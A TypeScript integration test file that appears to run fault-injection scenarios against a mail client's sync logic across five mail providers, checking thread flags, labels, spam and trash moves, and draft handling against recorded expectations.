        await safeAttack(
          "wave14-attachment-preserve",
          mb.accountId,
          `${mb.providerKind}-attachment-free-reply`,
          async () => {
            const convId = `CONV_ATT_PRESERVE_${mb.accountId}`;
            await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
              providerKind: mb.providerKind,
              email: mb.email,
              folder: "inbox",
              from: "marcus@acme.test",
              to: [mb.email],
              subject: replySubject,
              conversationId: convId,
              inReplyTo: rootMsgId,
              isRead: false,
              textBody: `${replyToken} — plain-text follow-up reply with zero attachments.`,
              htmlBody: `<p>${replyToken} — plain-text follow-up reply with zero attachments.</p>`,
            });
            await recordExpectation();
            return `convId=${convId}`;
          },
        );
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const smtpPort = mb.providerKind === "imap" ? ep.imapSmtpPort : ep.protonSmtpPort;

        await safeAttack("wave14-attachment-preserve", mb.accountId, "imap-attachment-free-reply", async () => {
          const raw = buildMimeMessage({
            from: "Marcus Vance <marcus@acme.test>",
            to: [mb.email],
            subject: replySubject,
            date: new Date(),
            messageId: `<att-preserve-reply-${mb.accountId}@chaos.test>`,
            inReplyTo: rootMsgId,
            references: [rootMsgId],
            textBody: `${replyToken} — plain-text follow-up reply with zero attachments.`,
          });
          await sendSmtpMessage(host, smtpPort, mb.email, mb.secret, "marcus@acme.test", mb.email, raw);
          await recordExpectation();
          return `deliveredViaSmtp=${replySubject}`;
        });
      }
    }),
  );
}

/**
 * Wave 15 — Same-Delta Cross-Folder Thread Arrival (all 5 providers).
 *
 * Delivers a brand-new 2-message conversation across two non-INBOX folders BEFORE the next delta sync:
 *   - Root (T - 120s) in Sent: UNREAD, STARRED, carrying `budget-brief-<accountId>.pdf`
 *   - Reply (T - 10s) in Archive: READ, UNSTARRED, zero attachments, referencing the root
 *
 * Neither folder triggers IDLE, so both messages are guaranteed to be fetched in the SAME delta sync
 * (e.g., IMAP `Sent` chunk followed by `Archive` chunk in one `imapDeltaSync` pass).
 *
 * Targets `storeThreadsAndMessages`'s `earlierSeen` fast-path in `src/services/imap/imapSync.ts`
 * (lines 242-347), which skips querying `existingDbMsgs` when an earlier message in the same thread
 * was already stored in an earlier folder/chunk of the same delta sync — corrupting `message_count`,
 * `is_read`, `is_starred`, and `has_attachments` on the `threads` row.
 */
async function runWave15CrossFolderSameDeltaThread(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const rootSubject = `Cross-Folder Delta Thread [${mb.accountId}]`;
      const replySubject = `Re: ${rootSubject}`;
      const rootMsgId = `<cross-folder-root-${mb.accountId}@chaos.test>`;
      const replyMsgId = `<cross-folder-reply-${mb.accountId}@chaos.test>`;
      const attachmentFilename = `budget-brief-${mb.accountId}.pdf`;
      const rootToken = `CROSS_FOLDER_ROOT_${mb.accountId}`;
      const replyToken = `CROSS_FOLDER_REPLY_${mb.accountId}`;

      await safeAttack(
        "wave15-cross-folder-delta",
        mb.accountId,
        `${mb.providerKind}-same-delta-cross-folder-thread`,
        async () => {
          await adminFault(ep.adminUrl, "/fault/deliver-cross-folder-thread", {
            providerKind: mb.providerKind,
            accountId: mb.accountId,
            email: mb.email,
            rootSubject,
            replySubject,
            rootMsgId,
            replyMsgId,
            attachmentFilename,
            rootToken,
            replyToken,
          });
          return `sent+archive=${rootSubject}`;
        },
      );
    }),
  );
}

/**
 * Wave 16 — Server-Side Spam & Trash Lifecycle (all 5 providers).
 *
 * Tests 3 seeded UNREAD INBOX messages per mailbox over each server's real wire protocol:
 *   1. "Spam Rescue Target"   : Phase 1 INBOX -> SPAM (marked READ) -> sync -> Phase 2 SPAM -> INBOX (marked UNREAD)
 *   2. "Permanent Spam Target": Phase 1 INBOX -> SPAM (marked READ) -> stays in SPAM
 *   3. "Trash Quarantine Target": Phase 1 INBOX -> TRASH (marked READ) -> stays in TRASH
 *
 * Targets:
 *  - Stale `UNREAD` label in `thread_labels` after server-side `\Seen` / expunge reconciliation
 *    (`src/services/imap/imapSync.ts` lines 1473–1499 updates `STARRED` but never `UNREAD`).
 *  - Recipient autocomplete index (`mailbox_addresses`) failing to restore a legitimate sender
 *    rescued from SPAM -> INBOX (or leaking a quarantined SPAM sender) across folder-ordered syncs
 *    (`src/services/db/threads.ts:177`, `src/services/db/recipientIndex.ts:288`, `imapSync.ts`, `graphSync.ts`, `gmail/sync.ts`).
 *  - Duplicate message rows or stale `INBOX`/`SPAM`/`TRASH` labels after quarantine and rescue.
 */
async function runWave16SpamTrashLifecycle(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailRescueIds = new Map<string, string[]>();

  const ewsSoap = (mb: ChaosManifest["mailboxes"][number], body: string) =>
    fetch(ep.ewsUrl, {
      method: "POST",
      headers: {
        "Content-Type": "text/xml; charset=utf-8",
        Authorization: `Bearer ${mb.secret}`,
        "X-AnchorMailbox": mb.email,
      },
      body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
    });

  const findEwsItemsBySubject = async (
    mb: ChaosManifest["mailboxes"][number],
    folderId: string,
    subject: string,
  ): Promise<Array<{ id: string; changeKey: string }>> => {
    const xml = await (
      await ewsSoap(
        mb,
        `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="${folderId}"/></m:ParentFolderIds></m:FindItem>`,
      )
    ).text();
    const out: Array<{ id: string; changeKey: string }> = [];
    for (const match of xml.matchAll(/<t:Message>[\s\S]*?<\/t:Message>/g)) {
      const block = match[0];
      if (!block.includes(`<t:Subject>${subject}</t:Subject>`)) continue;
      const idMatch = block.match(/<t:ItemId Id="([^"]+)"(?: ChangeKey="([^"]*)")?/);
      if (idMatch?.[1]) {
        out.push({ id: idMatch[1], changeKey: idMatch[2] ?? "" });
      }
    }
    return out;
  };

  // --- Phase 1: Quarantine INBOX -> SPAM / TRASH and mark READ ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const rescueSubject = `Spam Rescue Target [${mb.accountId}]`;
      const permSpamSubject = `Permanent Spam Target [${mb.accountId}]`;
      const permTrashSubject = `Trash Quarantine Target [${mb.accountId}]`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave16-spam-trash", mb.accountId, "gmail-phase1-quarantine", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const findIds = async (q: string): Promise<string[]> => {
            const res = (await (
              await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(q)}`, { headers: auth })
            ).json()) as { messages?: Array<{ id: string }> };
            return (res.messages ?? []).map((m) => m.id);
          };
          const rescueIds = await findIds("Spam Rescue Target");
          const permSpamIds = await findIds("Permanent Spam Target");
          const permTrashIds = await findIds("Trash Quarantine Target");
          gmailRescueIds.set(mb.accountId, rescueIds);

          for (const id of [...rescueIds, ...permSpamIds]) {
            const r = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["SPAM"], removeLabelIds: ["INBOX", "UNREAD"] }),
            });
            if (!r.ok) throw new Error(`Gmail SPAM modify failed: HTTP ${r.status}`);
          }
          for (const id of permTrashIds) {
            const r = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["TRASH"], removeLabelIds: ["INBOX", "UNREAD"] }),
            });
            if (!r.ok) throw new Error(`Gmail TRASH modify failed: HTTP ${r.status}`);
          }
          return `spam=${rescueIds.length + permSpamIds.length} trash=${permTrashIds.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave16-spam-trash", mb.accountId, "graph-phase1-quarantine", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/inbox/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const msgs = listRes.value ?? [];
          const moveOne = async (subject: string, dest: "junkemail" | "deleteditems"): Promise<number> => {
            const matching = msgs.filter((m) => (m.subject ?? "").trim() === subject);
            for (const m of matching) {
              const pRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(m.id)}`, {
                method: "PATCH",
                headers: auth,
                body: JSON.stringify({ isRead: true }),
              });
              if (!pRes.ok) throw new Error(`Graph PATCH isRead failed: HTTP ${pRes.status}`);
              const mRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(m.id)}/move`, {
                method: "POST",
                headers: auth,
                body: JSON.stringify({ destinationId: dest }),
              });
              if (!mRes.ok) throw new Error(`Graph move to ${dest} failed: HTTP ${mRes.status}`);
            }
            return matching.length;
          };
          const c1 = await moveOne(rescueSubject, "junkemail");
          const c2 = await moveOne(permSpamSubject, "junkemail");
          const c3 = await moveOne(permTrashSubject, "deleteditems");
          return `spam=${c1 + c2} trash=${c3}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave16-spam-trash", mb.accountId, "ews-phase1-quarantine", async () => {
          const quarantine = async (subject: string, dest: "junkemail" | "deleteditems"): Promise<number> => {
            const items = await findEwsItemsBySubject(mb, "inbox", subject);
            for (const item of items) {
              const updRes = await ewsSoap(
                mb,
                `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${item.id}" ChangeKey="${item.changeKey}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>true</t:IsRead></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
              );
              if (!updRes.ok) throw new Error(`EWS UpdateItem IsRead failed: HTTP ${updRes.status}`);
              const mvRes = await ewsSoap(
                mb,
                `<m:MoveItem><m:ToFolderId><t:DistinguishedFolderId Id="${dest}"/></m:ToFolderId><m:ItemIds><t:ItemId Id="${item.id}"/></m:ItemIds></m:MoveItem>`,
              );
              if (!mvRes.ok) throw new Error(`EWS MoveItem to ${dest} failed: HTTP ${mvRes.status}`);
            }
            return items.length;
          };
          const c1 = await quarantine(rescueSubject, "junkemail");
          const c2 = await quarantine(permSpamSubject, "junkemail");
          const c3 = await quarantine(permTrashSubject, "deleteditems");
          return `spam=${c1 + c2} trash=${c3}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        const spamFolder = mb.providerKind === "proton" ? "Spam" : "Junk";

        await safeAttack("wave16-spam-trash", mb.accountId, "imap-phase1-quarantine", async () => {
          const moveFromInbox = async (topic: string, destFolder: string): Promise<number> => {
            const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "INBOX"`,
              `UID SEARCH SUBJECT "${topic}"`,
            ]);
            const match = (searchRes[2] ?? "").match(/^\* SEARCH\s+([0-9 ]+)$/m);
            const uids = match?.[1] ? match[1].trim().split(/\s+/).filter((u) => /^\d+$/.test(u)) : [];
            if (uids.length > 0) {
              const res = await runImapScript(host, port, mb.email, mb.secret, [
                `SELECT "INBOX"`,
                `UID STORE ${uids.join(",")} +FLAGS (\\Seen)`,
                `UID MOVE ${uids.join(",")} "${destFolder}"`,
              ]);
              if (!(res[3] ?? "").includes(" OK ")) {
                throw new Error(`IMAP UID MOVE to ${destFolder} failed: ${(res[3] ?? "").trim()}`);
              }
            }
            return uids.length;
          };
          const c1 = await moveFromInbox("Spam Rescue Target", spamFolder);
          const c2 = await moveFromInbox("Permanent Spam Target", spamFolder);
          const c3 = await moveFromInbox("Trash Quarantine Target", "Trash");
          return `spam=${c1 + c2} trash=${c3}`;
        });
      }
    }),
  );

  // Sync barrier: let SuiteMail sync the quarantined SPAM/TRASH state before Phase 2 rescue!
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 1500));

  // --- Phase 2: Rescue "Spam Rescue Target" from SPAM -> INBOX and mark UNREAD ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const rescueSubject = `Spam Rescue Target [${mb.accountId}]`;
      const permSpamSubject = `Permanent Spam Target [${mb.accountId}]`;
      const permTrashSubject = `Trash Quarantine Target [${mb.accountId}]`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave16-spam-trash", mb.accountId, "gmail-phase2-rescue", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const ids = gmailRescueIds.get(mb.accountId) ?? [];
          for (const id of ids) {
            const r = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["INBOX", "UNREAD"], removeLabelIds: ["SPAM"] }),
            });
            if (!r.ok) throw new Error(`Gmail SPAM->INBOX rescue failed: HTTP ${r.status}`);
          }
          return `rescued=${ids.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave16-spam-trash", mb.accountId, "graph-phase2-rescue", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/junkemail/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === rescueSubject);
          for (const m of matching) {
            const pRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(m.id)}`, {
              method: "PATCH",
              headers: auth,
              body: JSON.stringify({ isRead: false }),
            });
            if (!pRes.ok) throw new Error(`Graph rescue PATCH isRead=false failed: HTTP ${pRes.status}`);
            const mRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(m.id)}/move`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ destinationId: "inbox" }),
            });
            if (!mRes.ok) throw new Error(`Graph rescue move to inbox failed: HTTP ${mRes.status}`);
          }
          return `rescued=${matching.length}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave16-spam-trash", mb.accountId, "ews-phase2-rescue", async () => {
          const items = await findEwsItemsBySubject(mb, "junkemail", rescueSubject);
          for (const item of items) {
            const updRes = await ewsSoap(
              mb,
              `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${item.id}" ChangeKey="${item.changeKey}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>false</t:IsRead></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
            );
            if (!updRes.ok) throw new Error(`EWS rescue UpdateItem IsRead=false failed: HTTP ${updRes.status}`);
            const mvRes = await ewsSoap(
              mb,
              `<m:MoveItem><m:ToFolderId><t:DistinguishedFolderId Id="inbox"/></m:ToFolderId><m:ItemIds><t:ItemId Id="${item.id}"/></m:ItemIds></m:MoveItem>`,
            );
            if (!mvRes.ok) throw new Error(`EWS rescue MoveItem to inbox failed: HTTP ${mvRes.status}`);
          }
          return `rescued=${items.length}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        const spamFolder = mb.providerKind === "proton" ? "Spam" : "Junk";

        await safeAttack("wave16-spam-trash", mb.accountId, "imap-phase2-rescue", async () => {
          const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
            `SELECT "${spamFolder}"`,
            `UID SEARCH SUBJECT "Spam Rescue Target"`,
          ]);
          const match = (searchRes[2] ?? "").match(/^\* SEARCH\s+([0-9 ]+)$/m);
          const uids = match?.[1] ? match[1].trim().split(/\s+/).filter((u) => /^\d+$/.test(u)) : [];
          if (uids.length > 0) {
            const res = await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "${spamFolder}"`,
              `UID STORE ${uids.join(",")} -FLAGS (\\Seen)`,
              `UID MOVE ${uids.join(",")} "INBOX"`,
            ]);
            if (!(res[3] ?? "").includes(" OK ")) {
              throw new Error(`IMAP rescue UID MOVE to INBOX failed: ${(res[3] ?? "").trim()}`);
            }
          }
          return `rescued=${uids.length}`;
        });
      }

      // Record all 3 Wave 16 expectations for oracle verification
      await adminFault(ep.adminUrl, "/fault/record-spam-trash-expectation", {
        accountId: mb.accountId,
        subject: rescueSubject,
        senderEmail: `spam-rescue-${mb.accountId}@trusted-partner.test`,
        expectedFolderLabel: "INBOX",
        forbiddenFolderLabels: ["SPAM", "TRASH"],
        expectedIsRead: false,
        expectInRecipientIndex: true,
      });
      await adminFault(ep.adminUrl, "/fault/record-spam-trash-expectation", {
        accountId: mb.accountId,
        subject: permSpamSubject,
        senderEmail: `perm-spam-${mb.accountId}@junk.test`,
        expectedFolderLabel: "SPAM",
        forbiddenFolderLabels: ["INBOX", "TRASH"],
        expectedIsRead: true,
        expectInRecipientIndex: false,
      });
      await adminFault(ep.adminUrl, "/fault/record-spam-trash-expectation", {
        accountId: mb.accountId,
        subject: permTrashSubject,
        senderEmail: `trash-target-${mb.accountId}@promo.test`,
        expectedFolderLabel: "TRASH",
        forbiddenFolderLabels: ["INBOX", "SPAM"],
        expectedIsRead: true,
        expectInRecipientIndex: true,
      });
    }),
  );
}

/**
 * Wave 17: Multi-message thread partial/full flag transitions & STARRED/UNREAD label-state parity.
 *
 * Tests 4 deterministic 2-message INBOX threads per mailbox across ALL 5 providers:
 *   A ("mixed-arrival"): Single-sync arrival where older root is READ+UNSTARRED and newer reply is UNREAD+STARRED.
 *     -> Targets imapSync.ts storeThreadsAndMessages (which initializes conversationLabelIds only from firstMessage)
 *        and graphSync.ts recomputeThread (which never inserts STARRED into thread_labels).
 *   B ("partial-clear"): Phase 1 delivers both UNREAD+STARRED -> sync -> Phase 2 marks ONLY root READ+UNSTARRED.
 *     -> Thread must remain is_read=0, is_starred=1 with STARRED (and UNREAD on Gmail/IMAP/Proton) intact.
 *   C ("full-clear"): Phase 1 delivers both UNREAD+STARRED -> sync -> Phase 2 marks BOTH root & reply READ+UNSTARRED.
 *     -> Targets imapSync.ts flag reconciliation (lines 1465-1495) which updates threads.is_read=1 and deletes
 *        STARRED from thread_labels, but NEVER deletes stale UNREAD from thread_labels.
 *   D ("mark-unread"): Phase 1 delivers both READ+UNSTARRED -> sync -> Phase 2 marks ONLY reply UNREAD+STARRED.
 *     -> Targets imapSync.ts flag reconciliation (never inserts UNREAD into thread_labels when is_read flips 1->0)
 *        and graphSync.ts recomputeThread (never inserts STARRED into thread_labels).
 */
async function runWave17MultiMessageFlagTransitions(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  const deliverPair = async (
    mb: ChaosManifest["mailboxes"][number],
    tag: string,
    rootSubject: string,
    rootRead: boolean,
    rootStarred: boolean,
    replyRead: boolean,
    replyStarred: boolean,
  ): Promise<{ rootId: string; replyId: string }> => {
    const res = await fetch(`${ep.adminUrl}/fault/deliver-thread-pair`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        providerKind: mb.providerKind,
        accountId: mb.accountId,
        email: mb.email,
        tag,
        rootSubject,
        replySubject: `Re: ${rootSubject}`,
        rootRead,
        rootStarred,
        replyRead,
        replyStarred,
      }),
    });
    if (!res.ok) {
      throw new Error(`/fault/deliver-thread-pair failed: HTTP ${res.status} ${await res.text()}`);
    }
    return (await res.json()) as { rootId: string; replyId: string };
  };

  const setMessageFlags = async (
    mb: ChaosManifest["mailboxes"][number],
    messageId: string,
    isRead: boolean,
    isStarred: boolean,
  ): Promise<void> => {
    if (mb.providerKind === "gmail") {
      const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
      const addLabelIds: string[] = [];
      const removeLabelIds: string[] = [];
      if (isRead) removeLabelIds.push("UNREAD");
      else addLabelIds.push("UNREAD");
      if (isStarred) addLabelIds.push("STARRED");
      else removeLabelIds.push("STARRED");
      const r = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${encodeURIComponent(messageId)}/modify`, {
        method: "POST",
        headers: auth,
        body: JSON.stringify({ addLabelIds, removeLabelIds }),
      });
      if (!r.ok) throw new Error(`Gmail flag modify failed: HTTP ${r.status}`);
    } else if (mb.providerKind === "msgraph") {
      const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
      const r = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(messageId)}`, {
        method: "PATCH",
        headers: auth,
        body: JSON.stringify({ isRead, flag: { flagStatus: isStarred ? "flagged" : "notFlagged" } }),
      });
      if (!r.ok) throw new Error(`Graph flag PATCH failed: HTTP ${r.status}`);
    } else if (mb.providerKind === "ews") {
      const r = await fetch(ep.ewsUrl, {
        method: "POST",
        headers: {
          "Content-Type": "text/xml; charset=utf-8",
          Authorization: `Bearer ${mb.secret}`,
          "X-AnchorMailbox": mb.email,
        },
        body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body><m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${messageId}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>${isRead ? "true" : "false"}</t:IsRead></t:Message></t:SetItemField><t:SetItemField><t:FieldURI FieldURI="item:Flag"/><t:Message><t:Flag><t:FlagStatus>${isStarred ? "Flagged" : "NotFlagged"}</t:FlagStatus></t:Flag></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem></soap:Body></soap:Envelope>`,
      });
      if (!r.ok) throw new Error(`EWS UpdateItem flags failed: HTTP ${r.status}`);
    } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
      const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
      const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
      const flagList: string[] = [];
      if (isRead) flagList.push("\\Seen");
      if (isStarred) flagList.push("\\Flagged");
      const res = await runImapScript(host, port, mb.email, mb.secret, [
        `SELECT "INBOX"`,
        `UID STORE ${messageId} FLAGS.SILENT (${flagList.join(" ")})`,
      ]);
      if (!(res[2] ?? "").includes(" OK ")) {
        throw new Error(`IMAP UID STORE failed for UID ${messageId}: ${(res[2] ?? "").trim()}`);
      }
    }
  };

  type PairIds = {
    partial: { rootId: string; replyId: string };
    fullClear: { rootId: string; replyId: string };
    markUnread: { rootId: string; replyId: string };
  };
  const pairIdsByAccount = new Map<string, PairIds>();

  // --- Phase 1: Deliver all 4 two-message threads per mailbox and sync them into SuiteMail ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      await safeAttack("wave17-multi-flag", mb.accountId, "phase1-deliver", async () => {
        const subA = `W17 Mixed Arrival [${mb.accountId}]`;
        const subB = `W17 Partial Clear [${mb.accountId}]`;
        const subC = `W17 Full Clear [${mb.accountId}]`;
        const subD = `W17 Mark Unread [${mb.accountId}]`;

        await deliverPair(mb, "mixed", subA, true, false, false, true);
        const partial = await deliverPair(mb, "partial", subB, false, true, false, true);
        const fullClear = await deliverPair(mb, "fullclear", subC, false, true, false, true);
        const markUnread = await deliverPair(mb, "markunread", subD, true, false, true, false);
        pairIdsByAccount.set(mb.accountId, { partial, fullClear, markUnread });
        return "delivered=4-threads(8-msgs)";
      });
    }),
  );

  // Sync barrier: ensure SuiteMail caches all Phase 1 threads before Phase 2 in-place flag mutations!
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 2500));
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 2500));

  // --- Phase 2: Perform in-place server-side partial/full flag mutations on Threads B, C, D ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const ids = pairIdsByAccount.get(mb.accountId);
      if (!ids) return;
      const subA = `W17 Mixed Arrival [${mb.accountId}]`;
      const subB = `W17 Partial Clear [${mb.accountId}]`;
      const subC = `W17 Full Clear [${mb.accountId}]`;
      const subD = `W17 Mark Unread [${mb.accountId}]`;

      await safeAttack("wave17-multi-flag", mb.accountId, "phase2-mutate-flags", async () => {
        // Thread B: Clear ONLY root (reply stays UNREAD + STARRED)
        await setMessageFlags(mb, ids.partial.rootId, true, false);
        // Thread C: Clear BOTH root and reply (entire thread becomes READ + UNSTARRED)
        await setMessageFlags(mb, ids.fullClear.rootId, true, false);
        await setMessageFlags(mb, ids.fullClear.replyId, true, false);
        // Thread D: Mark ONLY reply UNREAD + STARRED (root stays READ + UNSTARRED)
        await setMessageFlags(mb, ids.markUnread.replyId, false, true);
        return "mutated=4-messages";
      });

      // Record oracle expectations for all 4 scenarios
      await adminFault(ep.adminUrl, "/fault/record-multi-flag-expectation", {
        accountId: mb.accountId,
        scenario: "mixed-arrival",
        rootSubject: subA,
        replySubject: `Re: ${subA}`,
        expectedRootRead: true,
        expectedRootStarred: false,
        expectedReplyRead: false,
        expectedReplyStarred: true,
        expectedThreadRead: false,
        expectedThreadStarred: true,
      });
      await adminFault(ep.adminUrl, "/fault/record-multi-flag-expectation", {
        accountId: mb.accountId,
        scenario: "partial-clear",
        rootSubject: subB,
        replySubject: `Re: ${subB}`,
        expectedRootRead: true,
        expectedRootStarred: false,
        expectedReplyRead: false,
        expectedReplyStarred: true,
        expectedThreadRead: false,
        expectedThreadStarred: true,
      });
      await adminFault(ep.adminUrl, "/fault/record-multi-flag-expectation", {
        accountId: mb.accountId,
        scenario: "full-clear",
        rootSubject: subC,
        replySubject: `Re: ${subC}`,
        expectedRootRead: true,
        expectedRootStarred: false,
        expectedReplyRead: true,
        expectedReplyStarred: false,
        expectedThreadRead: true,
        expectedThreadStarred: false,
      });
      await adminFault(ep.adminUrl, "/fault/record-multi-flag-expectation", {
        accountId: mb.accountId,
        scenario: "mark-unread",
        rootSubject: subD,
        replySubject: `Re: ${subD}`,
        expectedRootRead: true,
        expectedRootStarred: false,
        expectedReplyRead: false,
        expectedReplyStarred: true,
        expectedThreadRead: false,
        expectedThreadStarred: true,
      });
    }),
  );
}

/**
 * Append a raw RFC 5322 message to an IMAP mailbox over real TCP using RFC 3501 APPEND
 * and return the newly assigned UID from the UIDPLUS [APPENDUID uv uid] response.
 */
async function imapAppend(
  host: string,
  port: number,
  user: string,
  pass: string,
  folder: string,
  flags: string[],
  raw: Buffer,
): Promise<number> {
  return new Promise((resolve, reject) => {
    const socket = net.createConnection({ host, port });
    let buf = "";
    let stage: "greeting" | "login" | "append-cont" | "append-done" | "logout" = "greeting";
    let uid = 0;
    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error(`IMAP APPEND timed out at stage=${stage}`));
    }, 8000);

    socket.on("data", (chunk: Buffer) => {
      buf += chunk.toString("utf8");
      if (stage === "greeting" && buf.includes("\r\n")) {
        buf = "";
        stage = "login";
        socket.write(`A001 LOGIN "${user}" "${pass}"\r\n`);
      } else if (stage === "login" && /^A001 (OK|NO|BAD)/m.test(buf)) {
        if (!/^A001 OK/m.test(buf)) {
          clearTimeout(timer);
          socket.destroy();
          reject(new Error(`IMAP APPEND login failed: ${buf.trim()}`));
          return;
        }
        buf = "";
        stage = "append-cont";
        const flagStr = flags.length > 0 ? `(${flags.join(" ")}) ` : "";
        socket.write(`A002 APPEND "${folder}" ${flagStr}{${raw.length}}\r\n`);
      } else if (stage === "append-cont" && /^\+ /m.test(buf)) {
        buf = "";
        stage = "append-done";
        socket.write(raw);
        socket.write("\r\n");
      } else if (stage === "append-done" && /^A002 (OK|NO|BAD)/m.test(buf)) {
        if (!/^A002 OK/m.test(buf)) {
          clearTimeout(timer);
          socket.destroy();
          reject(new Error(`IMAP APPEND failed: ${buf.trim()}`));
          return;
        }
        const m = buf.match(/\[APPENDUID\s+\d+\s+(\d+)\]/i);
        uid = m?.[1] ? Number(m[1]) : 0;
        buf = "";
        stage = "logout";
        socket.write("A003 LOGOUT\r\n");
      } else if (stage === "logout" && /^A003 (OK|NO|BAD)/m.test(buf)) {
        clearTimeout(timer);
        socket.end();
        resolve(uid);
      }
    });
    socket.on("error", (err) => {
      clearTimeout(timer);
      reject(err);
    });
  });
}

/**
 * Wave 18: Server-Side Draft Lifecycle (Create -> Edit subject/body & remove attachment,
 * Send DRAFT -> SENT, Discard DRAFT -> purged) across ALL 5 providers over real wire protocols.
 *
 * Targets:
 *  - Graph/EWS storeGraphPage (src/services/microsoft/graphSync.ts): in-place draft edit with
 *    attachment removal never deletes stale attachment rows from `attachments` and leaves
 *    `threads.has_attachments = 1`.
 *  - Gmail deltaSync / applyIncrementalThread (src/services/gmail/sync.ts): draft PUT/send/delete
 *    label & message reconciliation (DRAFT -> SENT without retaining stale DRAFT).
 *  - IMAP/Proton imapDeltaSync (src/services/imap/imapSync.ts): Drafts APPEND + EXPUNGE lifecycle,
 *    attachment cleanup, FTS5 updates, and DRAFT -> SENT transitions.
 */
